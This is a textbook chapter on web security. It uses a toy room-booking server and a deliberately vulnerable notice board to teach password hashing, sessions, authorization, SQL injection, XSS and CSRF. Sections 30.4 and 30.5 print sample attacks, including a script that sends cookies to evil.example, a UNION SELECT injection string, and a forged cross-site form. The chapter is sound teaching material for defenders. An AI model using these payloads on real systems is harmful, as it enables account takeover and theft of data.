# Chapter 30. Web security

On October 12, somebody books the blue room for every evening of the next two weeks. The name on all fourteen bookings is "Lou". Lou calls Ana and is angry: "That was not me."

It is easy to believe. The page has a field called "Group", and `slotd` writes down whatever stands in it. Anybody in the building with a phone can be Lou. For three months, this has worked because everybody was friendly. And Ana has another wish: the groups want to book from home. Then not only the people in the building can reach the page, but everybody in the world.

So the page needs a **login**. That sounds like one form with a name and a password. It is not. A login raises five questions, and this chapter takes them one after the other. Who is asking? How do we recognize them at the next click? What may they do? What if their text is not text? And what if somebody else uses their browser?

By the end you should be able to:

- keep passwords so that a thief cannot use them, and say when a password is not enough;
- build a session that nobody can guess, steal with a script, or prepare in advance;
- check at each access whether this person may do this to this thing, and test it with a table;
- keep a stranger's text from becoming a command for a database or a program in a browser;
- explain how another website can act in the name of your user, and close this way twice.

You need the idea of the trust boundary and the three rules against mixed texts from Chapter 29, and the parts of a request from Section 19.2. In the examples, `slotd` stands beside `board`, a small page for the notices of the groups that Noor has written over a weekend in Python. It has a database, and it has every hole of this chapter.

## 30.1 Who is asking?

### The page is only a suggestion

Our page has a form. A browser shows it, a person fills it in, and the browser sends a request. It is tempting to think that requests look like our form. But this is what arrives:

```text
POST /book HTTP/1.1
Content-Length: 53

room=blue&day=2027-10-13&from=19:00&to=22:00&name=Lou
```

This is a text. Whoever can write a text can send it, with `curl` for example, and without ever having seen our page.

<figure>
<img src="../figures/fig30-1.svg" width="680" alt="Left the page in a browser with a menu of two rooms and a hidden name. Right the text that arrives. Both the browser and curl can write it.">
<figcaption><b>Figure 30.1</b> The server sees only the text on the right. Hidden fields, buttons that are not shown, and lists with two entries exist only in the browser of a polite person.</figcaption>
</figure>

So nothing that the page does protects us. A menu with two rooms does not keep anybody from sending a third one. A hidden field is not secret. A button that we do not show can still be pressed, by hand. All checks that matter are made **in the server**. Checks in the page are a help for friendly people, who learn earlier that something is missing.

### What we keep

To recognize Lou, there must be something that only Lou knows, and something in our files to compare it with. What do we keep? Look at it from the end, as in Section 29.4: one day, somebody steals this file. What can they do with it?

If the passwords themselves stand there, the thief is Lou from now on. And not only with us, since many people use the same password in several places.

Section 3.5 used a *hash* to find things quickly. There are also hash functions that are made for attackers. SHA-256 turns any text into 64 letters and digits, always the same ones, and nobody knows a way back other than trying texts. So one could keep only the hash of the password. At the login, one hashes what was typed, and compares.

That is better, but not good. Everybody can calculate the hashes of the ten million most frequent passwords once, and then look up each stolen hash. And if two groups have the same password, one can see it in the file. Therefore each account gets some random letters of its own, the **salt**. It is not secret. It stands beside the hash, and it is mixed with the password before hashing. Now a table that was made in advance is worthless, and each account has to be attacked separately.

<figure>
<img src="../figures/fig30-2.svg" width="680" alt="The same password of Lou and Sam in three files: the password itself, the hash alone, equal for both, and salt with hash, different for both.">
<figcaption><b>Figure 30.2</b> What a thief finds in the file, if two groups have chosen the same password. Only with a salt do the two lines look different, and no table made in advance fits.</figcaption>
</figure>

One problem remains. SHA-256 was built to be *fast*, and this helps the thief. One processor of my computer tries about nine million passwords per second. A list of ten million is done in about one second. Special machines are thousands of times faster.

So for passwords, one takes a function that is slow on purpose. The simplest one, PBKDF2, repeats the hash many times. With 600,000 rounds, the same processor tries only about 8 passwords per second. For Lou, a login takes an eighth of a second more. For the thief, the list now takes 14 days, for each account.

<figure>
<img src="../figures/fig30-3.svg" width="680" alt="Ten million passwords against one stolen line: about one second with SHA-256, 14 days with PBKDF2 and 600,000 rounds.">
<figcaption><b>Figure 30.3</b> How long one processor of my computer needs to try ten million passwords against one stolen line. The scale grows by ten with each step.</figcaption>
</figure>

Newer functions such as *Argon2id* also need much memory for each attempt, since thieves use chips with thousands of small processors that have little memory. The widely used advice of the OWASP foundation puts Argon2id first [1]. You do not write any of them yourself. They are in the libraries of every language, together with the salt and the comparison. What you must know is that a plain, fast hash is wrong here.

### What a password cannot do

Even with perfect storage, a password has a weakness: people choose it, and people type it into the wrong page.

From spring to autumn of 2023, somebody tried names and passwords at the company 23andMe, which examines the genes of its customers. They came from thefts at *other* websites. This is called **credential stuffing**, and it needs no hole at all in the attacked program. The report of the British data protection authority has the numbers [2].

<figure>
<img src="../figures/fig30-4.svg" width="680" alt="273,465 failed and 14,601 successful logins. Through the shared data of relatives, 155,592 people in the United Kingdom were affected.">
<figcaption><b>Figure 30.4</b> Credential stuffing at 23andMe, from May 1 to September 18, 2023. One of 20 attempts worked. And because the customers had shared data with their relatives, far more people were affected than accounts were opened.</figcaption>
</figure>

There were about 14,601 successful logins and 273,465 failed ones. Behind the opened accounts, a feature showed the data of relatives who had agreed to share them. In this way, the thieves got data of 155,592 people in the United Kingdom alone. A second proof at the login was offered since 2019. It was voluntary, and 0.2% of the customers had switched it on. The fine was 2.31 million pounds. **Evidence: medium.** This is an official investigation with access to the documents of the company, but it is one case.

Notice what the authority blamed. It was not the customers for their bad passwords. The company knew that people reuse passwords, and that voluntary protection is not used.

The American institute for standards, NIST, brought its rules up to date in 2025 [3]. They throw out several customs that have annoyed people for 20 years. Most of this stood already in the edition of 2017, and is still news in many companies. The minimum of 15 is new:

| old custom | rule today |
|---|---|
| at least 8 characters | at least 15, if the password is the only proof |
| a capital letter, a digit, a special character | no such rules: they lead to `Password1!` |
| a new password every 90 days | only if there is a sign that it was stolen |
| nothing | compare with a list of known bad and stolen passwords, and say why one was refused |
| pasting is forbidden | password managers must work |
| unlimited attempts | at most 100 wrong ones in a row for an account |

**Evidence: medium.** The rules are based on studies of stolen passwords and of what people really do. But they are a decision of experts, and no experiment has compared the whole package.

### Without a password

The real way out is a proof that cannot be typed into the wrong page. A **passkey** is a pair of two numbers that the phone makes for exactly one website. The private one never leaves the phone or the password manager. The website keeps only the public one. At the login, the website sends a random number, the phone signs it with the private key after a look at the finger or the face, and the website checks the signature. The standard for it is called *WebAuthn* [4].

<figure>
<img src="../figures/fig30-5.svg" width="680" alt="On rooms.example, the browser finds the passkey and signs. On r00ms.example, there is no passkey, so nothing is sent.">
<figcaption><b>Figure 30.5</b> A copied page has another name. The person overlooks it. The browser does not: it finds no passkey for this name, so there is nothing to give away.</figcaption>
</figure>

This closes three holes at once. A thief who steals our file finds only public keys. There is nothing to reuse. And a wrong page gets nothing. In October 2026, the FIDO alliance reported numbers from 15 large websites: at the participants that measured it, passkeys made up 36% of the successful logins, and 93% of the attempts with a passkey succeeded, compared with 78% for passwords and codes [5]. **Evidence: weak.** The alliance promotes passkeys, the participants chose themselves, and each one measured in its own way.

### What the center does

Which way fits the center? About 30 groups, and Ana knows all of them. A password that a group chooses would be used elsewhere, too. Passkeys belong to a person's phone, and a group is five people. So Tomas does something old-fashioned. The program makes the key, and Ana prints it on a card:

```text
$ ./slot group Lou
group: Lou
key:   2sifczsrrgn3nmg5vczt
```

Twenty letters by chance, from an alphabet of 32, are 100 bits: 32<sup>20</sup> possibilities. If a thief tried a million million per second, it would still take billions of years. This changes the calculation of this section. A slow hash protects passwords that can be guessed. This one cannot. So `slotd` may use one quick round of SHA-256 with a salt, and it needs no pause after wrong attempts to be safe. If *people* choose the password, both are necessary.

```c
/* Two groups with the same key have different hashes because of the salt. */
static void mix(const char *salt, const char *key, char hash[65]) {
    char text[200]; int n = snprintf(text, sizeof text, "%s:%s", salt, key);
    hash_text(text, (size_t)n < sizeof text ? (size_t)n : sizeof text - 1, hash);
}
```

The price: nobody remembers this key, so it is stored in the browsers of the group, or it hangs on a refrigerator. And if one member leaves the group in anger, Ana has to make a new one. This is a decision for *this* center, and it is written down with its reasons (Section 17.6).

### Check yourself

A colleague suggests: "At a failed login, we should say whether the name or the password was wrong. That is friendlier." What do you answer? And what about the time that the answer takes?

<details><summary>Answers</summary>

It is friendlier, also to an attacker. With a list of names, they find out who has an account here. For a sports club this is harmless. For a clinic or a dating page, it is already a secret. So say: "This name and this password do not belong together."

The time can say the same. If the program calculates the slow hash only for known names, an unknown name gets its answer an eighth of a second earlier. So one calculates it for unknown names, too, and throws the result away. Look at `groups_enter` in version 1.8: it uses the salt "nobody" in this case.
</details>

## 30.2 The next click

### A web server forgets

Lou has logged in. One second later, Lou presses "Book". This is a new request, perhaps over a new connection. Nothing in it says that it comes from the same person. HTTP has no memory.

Asking for the key at each click is out of the question. So after the login, the server gives the browser a number, and the browser shows it with each request. The server gives it in the line `Set-Cookie`, and the browser sends it back in the line `Cookie`. A **cookie** is nothing more than this: a small text that a website puts into a browser, and that the browser sends back to this website, and only to this one, by itself.

<figure>
<img src="../figures/fig30-6.svg" width="680" alt="A session: login with the key, the server answers with a number, the browser shows the number at each click, logout ends it.">
<figcaption><b>Figure 30.6</b> The key travels once. After that, the number stands for it. Between login and logout, the number is worth as much as the key.</figcaption>
</figure>

The time in which a number is valid is a **session**. This is how the answer of `slotd` 1.8 to the right key begins:

```text
HTTP/1.1 303 See Other
Location: /
Set-Cookie: slot=xamkr66xn3n32phc2rb96ive46; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=43200
```

Read the last sentence of the figure's caption once more. Whoever has this number *is* Lou. So the number has to be protected on its whole way, and each word in this line closes one way to get it.

### Four ways to a stranger's number

**Guess it.** Noor's `board` takes the time in seconds as the number: `1790000000`. Whoever sees that Lou has just written something tries the last ten minutes, and that is 600 attempts. The number in `slotd` has 26 random letters with 5 bits each, 130 bits. They come from the operating system, which collects real chance. The usual function for random numbers, `rand`, must never be used here, since its next value can be calculated from the earlier ones.

**Read it.** If a stranger's script runs on our page, it can read the cookies of the page. `HttpOnly` forbids it. `Secure` means: send it only through an encrypted connection. Without encryption, everybody in the same open wireless network could read it. This is why the program in front of `slotd` speaks HTTPS, which encrypts the connection and proves that the server has the name that stands in the address.

**Steal the file.** `slotd` keeps the sessions in a file, so that they survive a new version. In the file, there is only the *hash* of each number. Since the number cannot be guessed, one quick hash is enough here, too.

**Prepare it.** This one is less obvious. An attacker opens the page, gets a number, and slips it into Lou's browser, for example through a computer that both use. Then the attacker waits until Lou logs in. If the server keeps the number and only notes "this is Lou now", the attacker, who knows it, is Lou as well. This is called **session fixation**. The remedy is simple: make a *new* number at each login.

```c
/* The browser gets a new number after each login, so a number that somebody has slipped to it before is worth nothing.
   HttpOnly: no script can read it. Secure: it never travels without encryption. SameSite: other websites cannot send it along with a form. */
static void log_in(const struct request *r, struct answer *a) {
    char mark[65], id[SESSION_ID]; const char *name = http_field(r, "name");
    if (!groups_enter(name, http_field(r, "key"), mark)) { web_say(a, 403, "This group and this key do not belong together"); return; }
    if (!session_new(name, mark, (long)time(NULL), id)) { web_say(a, 500, "Something went wrong"); return; }
    web_say(a, 303, "Welcome");
    snprintf(a->more, sizeof a->more, "Location: /\r\nSet-Cookie: slot=%s; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=%d\r\n", id, SESSION_LONGEST);
}
```

### The end

When is a session over? `board` answers a logout by deleting the cookie in the browser. This looks right. But the number itself is still valid, and whoever has copied it is still inside. A logout must delete it *in the server*.

The same holds for time: after 12 hours, `slotd` does not accept the number any more, whatever the browser says about `Max-Age`. And it holds for the most important case. If Lou gets a new key because the old one was stolen, the thief must be thrown out as well. So each session remembers with which key it was opened, and `session_find` checks whether this is still the present one:

```c
bool session_find(const char *id, long now, char name[GROUPS_NAME]) {
    char hash[65]; struct line l; bool found = false; FILE *f = strlen(id) == SESSION_ID - 1 ? fopen(DATA, "r") : NULL;
    if (!f) return false;
    hash_text(id, strlen(id), hash);
    while (!found && next(f, &l)) found = strcmp(l.hash, hash) == 0;
    fclose(f);
    if (!found || over(&l, now) || !groups_still(l.name, l.mark)) return false;
    strcpy(name, l.name);
    return true;
}
```

### A number or a letter?

There is a second way to build it, which you will often meet. The server does not keep any list. It gives the browser a small text: "This is Lou, valid until 22:00", and signs it with a key that only the server has. This is a **signed token**, and its best known form is called JWT. Whoever changes one letter destroys the signature.

<figure>
<img src="../figures/fig30-7.svg" width="680" alt="A number needs a list in the server, and can be deleted there. A signed token carries name, time, and signature, and cannot be taken back.">
<figcaption><b>Figure 30.7</b> Two ways to remember. The number is worthless without the list. The letter carries everything with it, so any server can check it, and none can take it back.</figcaption>
</figure>

The advantage appears if there are 50 servers: each one can check the letter alone, without asking a common list. The price appears at the logout. The letter is valid until 22:00, and there is no list from which one could delete it. So such tokens are made short, five or ten minutes, and beside them there is a second, long one, for which there *is* a list again. For one server, or for ten with a common database, the plain number is simpler and safer.

### Check yourself

A shop writes into the cookie: `user=lou; discount=0; admin=no`. What happens? Would it help to turn it into letters that nobody can read, for example with Base64?

<details><summary>Answers</summary>

Lou opens the tools of the browser, or uses `curl`, and sends `user=ana; discount=90; admin=yes`. The cookie comes from the browser, so it lies outside of the trust boundary. Base64 is only another way of writing. Everybody can turn it back and forth, and there is no secret in it. Two things help: keep the data in the server and give out only a number, or sign the text.
</details>

## 30.3 May they do this?

### Knowing who is not enough

In May 2019, Brian Krebs, a journalist, wrote about First American, a large American company that insures the purchase of houses [6]. Somebody who had received a link to a document of the company had looked at the link closely. It contained a number with nine digits. They changed one digit, and saw the document of somebody else.

<figure>
<img src="../figures/fig30-8.svg" width="680" alt="Links with document numbers that go up by one. Each of them shows the document of somebody else, without a login.">
<figcaption><b>Figure 30.8</b> The hole at First American: count up, and read. For each number, the server asked "does this document exist?", and never "whose is it, and who is asking?".</figcaption>
</figure>

About 885 million files could be read in this way, going back to 2003: bank account numbers, tax records, copies of driver's licenses. **Evidence: medium.** Krebs checked the hole and asked the company, which closed the page. How many strangers had really looked is a different question, and this number does not answer it.

There was no trick. The program did exactly what it was written to do. A check was *missing*. This kind of hole is called **broken access control**, and the special case with the number in the link has the name *insecure direct object reference*. In the lists of OWASP, which collect data from firms that test web programs, broken access control was in first place in 2021 and again in 2025 [7]. **Evidence: weak.** The firms are not a random sample, and part of the order comes from a survey. But the reason is easy to understand: no tool can know who *may* do what. It stands in the head of Ana.

Proving who somebody is, is called **authentication**. Deciding what they may do is **authorization**. They are two questions. The login answers only the first one.

### Ask at each door

These are the rules that Ana has given for the center:

- Everybody may see when a room is taken. Only groups may see by whom.
- A group books only for itself.
- A group cancels only its own bookings.
- `/metrics` is only for programs inside the building.

And this is what became of them in `slotd`:

```c
/* Is this form from one of our pages, and is somebody logged in? Everything that changes something asks this first. */
static bool may_change(const struct request *r, const struct who *who, struct answer *a) {
    if (!who) { web_say(a, 403, "Please log in first"); return false; }
    if (strcmp(http_field(r, "form"), who->form) != 0) { web_say(a, 403, "This page is too old. Please go back to the rooms"); return false; }
    return true;
}

/* A booking of another group gets the same answer as one that does not exist, so nobody learns anything from trying numbers. */
static void cancel(const struct request *r, const struct who *who, struct answer *a) {
    char text[100]; int id = atoi(http_field(r, "number")); const struct booking *b = store_find(id);
    if (!b || strcmp(b->name, who->name) != 0) { web_say(a, 404, "Your group has no such booking"); return; }
    bool gone = store_cancel(id);
    snprintf(text, sizeof text, "Canceled: number %d", id); web_say(a, 200, text); a->changed = gone;
}
```

Four things are worth looking at.

First, the name for a booking comes from the *session*. In the old version, it was a field in the form. If a program knows who somebody is, it must not ask them again. In `board`, there is a hidden field with the name, and whoever changes it writes in the name of another group.

Second, the check is about *this* booking: `strcmp(b->name, who->name)`. "Is somebody logged in?" would let every group cancel everything.

Third, the check stands where the change happens. Whether the page shows a button "Cancel" has nothing to do with it. That is only politeness (Section 30.1).

Fourth, "this booking belongs to somebody else" and "this booking does not exist" get the same answer, 404. Otherwise one could learn from the answers which numbers exist. For bookings, this is almost nothing. For the private notices in `board`, or the patients of a clinic, it is much.

### A table instead of an opinion

How does one find a check that is missing? One cannot see it by reading, since there is nothing to see. A tool does not find it. What works is to write down the table of all people and all actions, and to test each field.

<figure>
<img src="../figures/fig30-9.svg" width="680" alt="Who may do what in slotd 1.8: 21 fields. Somebody may only see the times. A group may see names, book for itself, and cancel its own. Only a program inside may read the metrics.">
<figcaption><b>Figure 30.9</b> Who may do what in <code>slotd</code> 1.8. Each field is a test. Most of the fields say no, and these are the ones that nobody tries by hand.</figcaption>
</figure>

With three kinds of visitors and seven actions, there are 21 tests. Fifteen lines of a program can do it: for each visitor, for each action, send the request, and compare the status with the table. If somebody adds an eighth action, the table has a row without entries, and the question "who may do this?" is asked on the day on which it is cheap.

If a program grows, one turns the check around, too, following the principle of safe defaults: a central place refuses everything, and each action has to say who may do it. If somebody forgets it, a user complains the next day. With a check in each action, forgetting it is silent.

### Check yourself

A web address for a bill looks like this: `/bill/7f3a91c2e8d04b5f`. The number has 16 random letters and digits. A colleague says: "Nobody can guess this, so we need no check." Is this right?

<details><summary>Answers</summary>

Nobody can guess it. But an address is not kept like a key. It stands in the history of the browser, in the log of the program in front, and in mails that are forwarded. Older browsers even tell it to the next website, in the line `Referer`, when somebody clicks a link. So it is a second wall, but not the first one. There are cases in which it is accepted on purpose: "whoever has the link may see it". Then it should be possible to make the link invalid, and it should end after a while.
</details>

## 30.4 When their text is not text

### The database

`slotd` keeps its bookings in a file of its own. Most web programs use a database, and talk to it in the language SQL. Noor's `board` searches like this:

```python
db.execute(f"SELECT title, name FROM notice WHERE title LIKE '%{q}%'")
```

`q` is what somebody has typed into the search field. You have seen this mistake in Chapter 29, with a shell. One program puts together its own text and a stranger's text, and another one takes the result apart. Somebody searches for this:

```text
%' UNION SELECT name, secret FROM account --
```

The quote ends the text of the program. `UNION` adds the results of a second question. `--` turns the rest into a comment. The page now shows the notices, and below them all accounts with their hashes. This is an **SQL injection**.

<figure>
<img src="../figures/fig30-10.svg" width="680" alt="Mixed: the search text ends the quote, and UNION SELECT becomes a second question. Apart: the command has a question mark, and the text stands beside it.">
<figcaption><b>Figure 30.10</b> The same search text on two ways. Put into the command, it becomes a part of the question. Handed over beside it, it is a strange title that no notice has.</figcaption>
</figure>

The remedy is the first rule of Section 29.3: do not mix. Each database has a way to send the command and the values separately, with a `?` at the place of the value. This is called a **prepared statement** or a query with parameters:

```python
db.execute("SELECT title, name FROM notice WHERE instr(title, ?)", (q,))
```

This is what the two ways give, once for "Choir" and once for the text above:

```text
'Choir'
  mixed: [('Choir on Friday', 'Lou')]
  apart: [('Choir on Friday', 'Lou')]
"%' UNION SELECT name, secret FROM account --"
  mixed: [('Choir on Friday', 'Lou'), ('Lou', '65e5...')]
  apart: []
```

Doubling each quote would also work here, if one did it everywhere and knew all rules of this one database. It is the third choice, not the first. The holes are old and well known, and they still cost dearly. On May 27, 2023, a criminal group began to use an SQL injection in MOVEit, a program with which companies exchange files [8]. The program stood open on the internet by its nature. Through the hole, the group put a small program of its own on the servers and fetched the files of the customers. Nobody had to click on anything.

### The browser

The next reader who takes our text apart is the browser. A page consists of *elements*, such as `<p>` for a paragraph or `<script>` for a program. An element can have *attributes*, such as `value="Lou"` in an input field. `board` puts the title of a notice into the page as it is. Somebody writes a notice with this title:

```text
Free cake <script>fetch('https://evil.example/' + document.cookie)</script>
```

Whoever looks at the page sees "Free cake". And their browser runs the program in it. For the browser, there is no difference: the script came from our server, so it is ours. It can read the page, press every button, and send all of it away, with the rights of the person who is looking. This is called **cross-site scripting**, short **XSS**.

<figure>
<img src="../figures/fig30-11.svg" width="680" alt="An attacker writes one notice with a script. The server keeps it and gives it to Lou, Sam, and Mei. In each browser, it runs with the rights of this person.">
<figcaption><b>Figure 30.11</b> The victim of this hole is not the server but everybody who reads the page. One notice is enough for all visitors.</figcaption>
</figure>

How quickly this can grow was shown in October 2005. Samy Kamkar put a text on their own page in the network MySpace [9]. It made each visitor send a friend request to Samy, and copied itself into the page of the visitor. In less than 20 hours, there were more than a million, by Samy's own account. MySpace had tried to protect itself. It removed the word `javascript`, forbade most elements, and removed certain quotes. The page with Samy's explanation reads like a tour of a list of the bad. In the end, `java`, a new line, and `script` got through, because some browsers put them together again.

So we do not remove anything. We **translate** for the next reader. In a page, `<` is written as `&lt;` or `&#60;`. The browser shows a `<`, and it does not begin an element. In `slotd`, `add_text` has done this since July for the five characters `<`, `>`, `&`, `"`, and `'`. Now you know why, and also why there are five. `<` is enough between two elements. But a text can also stand *inside* an attribute, as in `<input value="...">`. There, it is the quote that ends the place.

The place decides which translation is right:

| where the text goes | what is dangerous | what to do |
|---|---|---|
| between elements | `<` and `&` | translate them |
| in an attribute with quotes | the quote | translate it, too |
| in an address, `href="..."` | `javascript:...`, which has none of the five characters | allow only `https:` and `http:` |
| in a script | almost everything | do not do it. Put it into an attribute, and let the script read it |

The third line is the one that people forget. `board` has a field for a link. With the "link" `javascript:alert(1)`, a click runs a program, although not a single `<` was typed.

In practice, a library for templates makes the pages. It translates every text by itself, unless one tells it not to. That is the safe default again. It leaves two places for the review: where somebody has switched it off, and addresses.

### A second wall

One forgotten place among hundreds is enough. So the server also tells the browser what our pages are allowed to do at all. The line for it is called **Content Security Policy**, short CSP:

```c
/* What a browser may do with our pages: run no scripts, load nothing, send forms only to us, and show them in no other page. */
static const char safe[] = "Content-Security-Policy: default-src 'none'; style-src 'unsafe-inline'; form-action 'self'; base-uri 'none'; frame-ancestors 'none'\r\n"
                           "X-Content-Type-Options: nosniff\r\nReferrer-Policy: same-origin\r\n";
```

`default-src 'none'` says: load nothing, run nothing. If a stranger's script gets into our page in spite of everything, the browser does not run it. For `slotd`, this was easy, since its page has no scripts. Pages with many scripts have to name them, for example with a random number that is new in each answer. If one writes down a long list of allowed websites instead, it helps little. In 2016, engineers at Google examined the policies of 1.7 million hosts, and more than 94% of the policies that tried to limit scripts had no effect [10]. **Evidence: medium.** The count is very large, but it is from 2016, and it shows what is possible, not what was attacked.

### Check yourself

`board` shows what was searched: `<input name="q" value="{q}">`. A program translates `<` and `>`, and nothing else. Write a search text that runs a script when somebody moves the mouse over the field. How does it get to the victim?

<details><summary>Answers</summary>

`" onmouseover="alert(1)`. The first quote ends the value, and then comes a new attribute. No `<` is needed.

The text is not kept anywhere. The attacker sends a link: `/?q=%22%20onmouseover%3D...`. Whoever clicks it gets a page from *our* server with the script in it. This form is called reflected XSS, and the one with the notice is called stored XSS.
</details>

## 30.5 Somebody else's page

### The obedient browser

Lou is logged in and reads another website in a second tab, perhaps one about guitars. In this page stands:

```html
<form method="post" action="https://rooms.example/cancel">
  <input type="hidden" name="number" value="17">
  <button>Show the guitar</button>
</form>
```

Lou presses the button. The browser sends the form to *our* server. And as always when it sends something to us, it adds our cookie. For `slotd`, this is a request from Lou, with Lou's number, for Lou's booking 17. All checks of Section 30.3 say yes.

<figure>
<img src="../figures/fig30-12.svg" width="680" alt="Lou's browser has our cookie. A page about guitars makes it send a form to our server, and the browser adds the cookie.">
<figcaption><b>Figure 30.12</b> The other website never sees the cookie. It does not have to. It only has to get the browser to send something, and the browser adds the cookie by itself.</figcaption>
</figure>

This is **cross-site request forgery**, short **CSRF**. It does not even need the click, since a script on the other page can send the form as soon as the page is open.

Why can the other page not simply read our page, then? Because browsers have a basic rule, the **same-origin policy**: a page may only read what comes from its own origin. The *origin* is the protocol, the name, and the port together, like `https://rooms.example`. But the rule is about *reading*. *Sending* a form to another website has always been allowed, since the web would not work otherwise.

### Three locks

**The cookie stays at home.** With `SameSite=Lax`, the browser does not add the cookie if another website sends a form to us. It still adds it if somebody follows a normal link to our page, so Lou stays logged in. With it, the attack fails in all present browsers, under two conditions. The cookie must really say so. And nothing may change through a mere link, that is, through `GET`. In `board`, the address `/delete?id=3` deletes. So a link with a friendly text is enough, or a page that sends the visitor on to this address by itself. (In older browsers, even a picture with this address was enough, since the cookie went along with pictures, too.) The old rule from Section 19.2, that `GET` changes nothing, is now also a rule for safety.

**The form shows where it comes from.** Each form of `slotd` with which a group changes something contains a hidden number that is calculated from the number of the session. The other website cannot know it, since it cannot read our page. `may_change` compares it. This also works in old browsers, and with neighbors. Suppose the center also had a shop. `shop.center.example` and `rooms.center.example` are different origins. But they lie under the same registered name, `center.example`, so they count as the same *site*, and `SameSite` does not separate them.

**The browser says where it comes from.** For some years, browsers have sent a line `Sec-Fetch-Site`. It says `same-origin`, `same-site` for a neighbor, `cross-site`, or `none` if the person has typed the address. A page cannot forge it. Browsers send it only to servers with HTTPS and to the own computer. If it is missing, one compares the older line `Origin` with the name of the server. Filippo Valsorda examined all methods in 2025 and recommends it as the simplest one for new programs: refuse every request that changes something, unless it comes from the same origin [11]. **Evidence: opinion.** It is a careful analysis by an expert, and it has gone into the standard library of the language Go. New web libraries do it for you.

<figure>
<img src="../figures/fig30-13.svg" width="680" alt="SameSite stops a form from another website in a new browser, but not in an old one and not from a neighbor under the same domain. The number in the form stops all three. Sec-Fetch-Site does not help in an old browser. None stops a script in our own page.">
<figcaption><b>Figure 30.13</b> Which lock stops which visitor. <code>Sec-Fetch-Site</code> is shown alone, without the comparison of <code>Origin</code>. Only the number in the form stops all of the first three. Against a script in our own page, none of them helps, since it is at home there.</figcaption>
</figure>

`slotd` has the first two locks. One would almost be enough. But we have learned in Section 29.4 what a belief is worth, and the second one costs one short function and a hidden field in each form.

### Check yourself

A colleague wants to protect a form with a *second cookie* that contains a secret, without a field in the form. Does this help against CSRF?

<details><summary>Answers</summary>

No. The browser adds all cookies of our website by itself, the second one as well as the first. The proof must be something that the browser does *not* add by itself: a field in the form, or an extra line that only a script of our own page can set.
</details>

## 30.6 On an ordinary day

### Use what is there

In this chapter, we have written a login by hand. That was for learning, and because `slotd` has no libraries. In your next project, you should not do it. Every larger web library has sessions, protection against CSRF, templates that translate, and queries with parameters. All of it has been attacked by thousands of people and repaired. For the login itself, one can use a service, or let people log in with an account that they already have.

What a library cannot do for you is Section 30.3. Who may cancel what is a question about your center.

So here is the list for the review of a change in a web program:

- Does every action that changes something use `POST`, and is it protected against other websites?
- Where does each name and number come from: from the session or from the request?
- Does the check ask about *this* object, and does the table of tests have a row for it?
- Is there a place where a command, a page, or an address is put together from pieces?
- What stands in the log? No keys, no cookies, no numbers of sessions.

### What a machine may do here

Which of these holes do coding agents make today? In December 2025, the security company Tenzai let five well known agents build the same three programs from the same descriptions, and then searched the 15 results for holes [12].

<figure>
<img src="../figures/fig30-14.svg" width="680" alt="15 programs of five agents: 69 holes, none of them an SQL injection or a cross-site scripting. About six critical, 45 low or medium.">
<figcaption><b>Figure 30.14</b> The holes in 15 programs written by agents. The two classic holes, for which there is a fixed remedy, did not appear at all. The worst ones were missing checks: who may do this, and is this allowed at all?</figcaption>
</figure>

There were 69 holes, about half a dozen of them critical. Not one was an SQL injection or an XSS. The most serious ones concerned authorization and rules of the business, such as being allowed to do something that should not be possible. **Evidence: weak.** It is one company that sells security, with 15 programs, and the models of that month. But it fits what we have seen. If a hole has a remedy that is always the same, a machine has learned it from thousands of examples. If it depends on what Ana wants, it stands in no example.

So the work divides itself:

- **Give the table.** Write down who may do what, before the first line, and ask for a test for each field. This is the part that only you can deliver.
- **Name the library.** "Use the sessions and templates of the framework, and write none yourself" is a better task than "make it secure".
- **Let a second machine attack**, with your program running on your own computer, and accept only requests that you can repeat with `curl`.
- **Read every line that decides**, meaning each comparison of a name from the session with the owner of a thing. There are fewer of them than you think. In `slotd`, there are two.
- Not to a machine: who may see what, and what happens to people whose data have been stolen.

### Limits

`slotd` is not a bank. A key for a group cannot say *which* of the five people has canceled. Ana knows this and accepts it. A larger house would give an account to each person.

There are holes that have no section here. A program that fetches an address that a user has typed can be sent to servers inside the house. This is called *server-side request forgery*, and the firm in the study names it as the example for which no general rule exists. An uploaded file can be a page with a script. A login can be prepared as well: another website can log Lou into the account of the *attacker*, so that Lou's next booking lands there. `slotd` 1.8 is open to this, since its login form carries no number. The list of OWASP is a good place to go on [7].

And all of it ends at the person. Somebody calls Ana: "This is Lou. We have lost our card. Could you read the new key to me?" There is a rule for this now: new cards are handed over in the hall.

On October 14, version 1.8 is installed. Thirty cards lie on Ana's desk. By the evening, 11 groups have logged in from home. On Saturday, when all of them want to book at once, the page needs seconds, and some phones get no answer at all.

## Summary

- The page is only a suggestion. A request is a text, and everybody can write it. All checks that matter are in the server.
- Keep passwords with a salt and a slow function. For keys that are chosen by chance and are long enough, a quick one is enough.
- People reuse passwords, so a second proof must not be voluntary where it matters. Passkeys belong to one website and cannot be given to a wrong one.
- The number of a session is worth as much as the key: random, new at each login, hidden from scripts, ended in the server.
- Authentication asks who it is, authorization asks what they may do. Ask at each access, about this object, with the name from the session. Test the table.
- Commands and values travel separately to a database. Texts are translated for the place in the page at which they stand.
- Another website can make a browser send something with our cookie. `GET` changes nothing, the cookie says `SameSite`, and the form carries a number that only our page knows.

## Lab 30. The board

`board` is Noor's program from the weekend, about 90 lines of Python with a database. You need a little Python for it. The few commands of SQL that appear are explained by the examples in Section 30.4. Friends can use the program. You attack it, close it, and see whether a program that behaves like a browser and like an attacker agrees. It takes about 210 minutes. Download [lab-30.zip](https://leorium.com/software-engineering/downloads/lab-30.zip) and run `sh run.sh`. 1 of 13 checks passes before you start.

1. **Attack first** (45 minutes): start `board` on your own computer and open it in a browser. Read the hash of a password through the search field. Log in as Lou without the password. Write a notice that opens a window in the browser of every visitor. Read a private notice. Make a file `evil.html` that deletes a notice of the person who opens it. (Today's browsers send no cookie along with a picture. Send the visitor on to the address instead.)
2. **Close it** (130 minutes): one kind of hole after the other. After each one, let the checks run. The friends must still be able to do everything, also with titles such as `Ana's "big" evening <3`.
3. **The table** (20 minutes): write the table of Figure 30.9 for `board`. Which fields does `attack.py` not test? Add one of them.
4. **What remains?** (15 minutes): name two attacks that your version still allows. The solution names three.

Attack only programs of your own, on your own computer. The same requests against somebody else's website are a crime in most countries, even if nothing is damaged.

<details><summary>Hints</summary>

- Begin with the injections. As long as they are open, everything else can be bypassed.
- `html.escape` translates all five characters. Count the places at which a value goes into the page. There are more than three.
- `hashlib.pbkdf2_hmac` and `secrets` are in the standard library. Do not forget where the salt has to stand so that you find it again.
- If a check is missing in one route, look for the others at which the same question should be asked.
- After a new password: which sessions may go on?

</details>

## Quiz 30

